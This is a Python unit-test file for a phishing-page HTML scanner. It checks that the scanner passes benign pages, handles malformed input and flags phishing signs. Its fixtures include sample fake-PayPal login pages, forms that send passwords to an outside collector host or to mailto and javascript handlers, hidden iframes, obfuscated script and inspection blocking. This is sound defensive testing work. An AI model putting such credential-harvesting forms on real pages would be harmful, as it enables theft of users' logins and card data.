"""
Tests for detection/html_analyzer.py

Run from the project folder:
    python -m unittest test_html_analyzer -v
"""

import unittest

from detection.html_analyzer import analyze_html


class HTMLAnalyzerTestCase(unittest.TestCase):
    """Shared helpers for every test class below."""

    def analyze(self, html, url="https://example.com"):
        return analyze_html(html, url)

    def codes(self, html, url="https://example.com"):
        return [f["code"] for f in self.analyze(html, url)["findings"]]

    # Failure messages show every finding, so you can see what went wrong.
    def assertFlags(self, html, code, url="https://example.com"):
        found = self.codes(html, url)
        self.assertIn(code, found, f"expected {code!r}, got {found}")

    def assertNotFlags(self, html, code, url="https://example.com"):
        found = self.codes(html, url)
        self.assertNotIn(code, found, f"did not expect {code!r}, got {found}")


# Pages that should be safe
class TestSafePages(HTMLAnalyzerTestCase):

    def test_normal_website_is_safe(self):
        html = """
        <html>
        <head><title>My Travel Blog</title></head>
        <body>
            <h1>Welcome to Nepal</h1>
            <p>Travel and adventure.</p>
            <a href="/about">About</a>
        </body>
        </html>
        """

        result = self.analyze(html)

        self.assertEqual(result["status"], "safe")
        self.assertEqual(result["risk_score"], 0)
        self.assertEqual(result["findings"], [])

    def test_google_resources_on_paypal_are_not_flagged(self):
        html = """
        <html>
        <head>
            <title>PayPal</title>
        </head>
        <body>
            <img src="https://google.com/logo.png">
        </body>
        </html>
        """

        result = self.analyze(html, "https://www.paypal.com")
        codes = [f["code"] for f in result["findings"]]

        self.assertNotIn("brand_assets", codes)
        self.assertEqual(result["status"], "safe")

    def test_brand_logo_without_brand_name_is_not_flagged(self):
        # A blog with a PayPal donate button never says "PayPal" in its
        # title or headings, so loading the logo alone is not suspicious.
        html = '<img src="https://www.paypal.com/donate.png"><p>Support my blog</p>'
        self.assertNotFlags(html, "brand_assets", "https://myblog.com")

    def test_normal_javascript_is_not_called_inspection_blocking(self):
        cases = {
            "form validation": "<script>function check(){ if (!ok) return false; }</script>",
            "jQuery click": '<script>$("a").click(function(){ return false; });</script>',
            "menu link": '<a href="#" onclick="toggleMenu(); return false">Menu</a>',
        }
        for name, html in cases.items():
            with self.subTest(case=name):
                self.assertNotFlags(html, "blocks_inspection")


# Phishing signs that must be found
class TestPhishingSigns(HTMLAnalyzerTestCase):

    def test_password_field_is_detected(self):
        self.assertFlags('<form><input type="password" name="password"></form>', "password_field")

    def test_uppercase_password_type_is_detected(self):
        self.assertFlags('<input type="PASSWORD" name="pass">', "password_field")

    def test_password_over_http_is_detected(self):
        self.assertFlags(
            '<input type="password" name="password">',
            "password_over_http",
            "http://example.com",
        )

    def test_fake_paypal_login_is_detected(self):
        html = """
        <html>
        <head><title>PayPal Login</title></head>
        <body>
            <h1>Welcome to PayPal</h1>
            <form>
                <input type="password" name="password">
            </form>
        </body>
        </html>
        """

        result = self.analyze(html, "https://paypal-secure-login.xyz")
        codes = [f["code"] for f in result["findings"]]

        self.assertIn("fake_brand_login", codes)
        self.assertIn(result["status"], {"suspicious", "dangerous"})

    def test_external_password_submission_is_detected(self):
        html = """
        <form action="https://collector-api.ru/save" method="post">
            <input type="password" name="password">
        </form>
        """
        self.assertFlags(html, "secret_to_other_site")

    def test_risky_form_destinations_are_detected(self):
        cases = {
            "mailto_form": '<form action="mailto:thief@mail.ru"><input name="email"></form>',
            "script_form": '<form action="javascript:steal()"><input name="email"></form>',
        }
        for code, html in cases.items():
            with self.subTest(code=code):
                self.assertFlags(html, code)

    def test_sensitive_card_fields_are_detected(self):
        html = '<input name="cc_number" placeholder="Card number"><input name="cvv">'
        self.assertFlags(html, "sensitive_fields")

    def test_scare_wording_is_detected(self):
        html = """
        <h1>Your account has been suspended</h1>
        <p>Verify your account within 24 hours.</p>
        """
        self.assertFlags(html, "scare_wording")

    def test_hidden_iframe_is_detected(self):
        html = '<iframe src="https://example.org" style="display:none"></iframe>'
        self.assertFlags(html, "hidden_iframe")

    def test_javascript_obfuscation_is_detected(self):
        html = '<script>eval("test"); atob("dGVzdA==");</script>'
        self.assertFlags(html, "obfuscated_js")

    def test_inspection_blocking_is_detected(self):
        cases = {
            "right-click return false": '<body oncontextmenu="return false"><p>x</p></body>',
            "right-click preventDefault": '<body oncontextmenu="event.preventDefault()"><p>x</p></body>',
            "F12 in a script": '<script>if (e.key === "F12") { e.preventDefault(); }</script>',
            "F12 in onkeydown": '<body onkeydown="if (event.keyCode == 123) return false"><p>x</p></body>',
        }
        for name, html in cases.items():
            with self.subTest(case=name):
                self.assertFlags(html, "blocks_inspection")

    def test_fake_brand_assets_are_detected(self):
        html = """
        <html>
        <head>
            <title>Google Account Login</title>
        </head>
        <body>
            <img src="https://google.com/logo.png" alt="Google">
            <form>
                <input type="password" name="password">
            </form>
        </body>
        </html>
        """
        self.assertFlags(html, "brand_assets", "https://fake-example.com")

    def test_redirect_to_other_site_is_detected(self):
        html = '<meta http-equiv="refresh" content="0; url=https://evil.example.net/login">'
        self.assertFlags(html, "meta_redirect")


# Bad input must never crash the scanner
class TestRobustness(HTMLAnalyzerTestCase):

    def test_invalid_url_is_rejected(self):
        result = self.analyze("<html></html>", "javascript:alert(1)")

        self.assertEqual(result["status"], "invalid")
        self.assertIsNotNone(result["error"])

    def test_non_text_html_is_rejected(self):
        for bad in (None, 123, ["<p>"]):
            with self.subTest(html=bad):
                result = self.analyze(bad)
                self.assertEqual(result["status"], "invalid")
                self.assertIsNotNone(result["error"])

    def test_bytes_are_accepted(self):
        result = self.analyze(b"<html><body><p>Hello</p></body></html>")
        self.assertEqual(result["status"], "safe")

    def test_empty_and_broken_html_do_not_crash(self):
        for html in ("", "<", "<html><body><form><input", "<<<>>>"):
            with self.subTest(html=html):
                self.assertNotEqual(self.analyze(html)["status"], "invalid")

    def test_broken_links_do_not_crash(self):
        # A phishing kit could add one broken link to crash the scan.
        cases = {
            "image": '<img src="http://[oops">',
            "form": '<form action="http://[x/login"><input type="password"></form>',
            "iframe": '<iframe src="https://[::1"></iframe>',
            "redirect": '<meta http-equiv="refresh" content="0;url=http://[bad">',
        }
        for name, html in cases.items():
            with self.subTest(case=name):
                result = self.analyze(html)
                self.assertNotEqual(result["status"], "invalid")


# Shape of the report
class TestReportFormat(HTMLAnalyzerTestCase):

    def test_report_contains_required_fields(self):
        result = self.analyze("<html><body>Test</body></html>")

        required = {
            "url", "domain", "title", "risk_score", "status",
            "issues", "findings", "stats", "error",
        }

        self.assertTrue(required.issubset(result.keys()))

    def test_score_status_and_finding_order_are_valid(self):
        html = """
        <title>PayPal Login</title>
        <h1>Your account has been suspended</h1>
        <form action="https://collector-api.ru/save">
            <input type="password"><input name="cvv">
        </form>
        <script>eval(atob("x"))</script>
        """
        result = self.analyze(html, "https://paypal-secure-login.xyz")
        points = [f["points"] for f in result["findings"]]

        self.assertTrue(0 <= result["risk_score"] <= 100)
        self.assertEqual(result["status"], "dangerous")
        self.assertEqual(points, sorted(points, reverse=True))

    def test_script_count_ignores_script_text_inside_strings(self):
        html = '<script>document.write("<script src=a.js><\\/script>")</script>'
        self.assertEqual(self.analyze(html)["stats"]["scripts"], 1)


if __name__ == "__main__":
    unittest.main()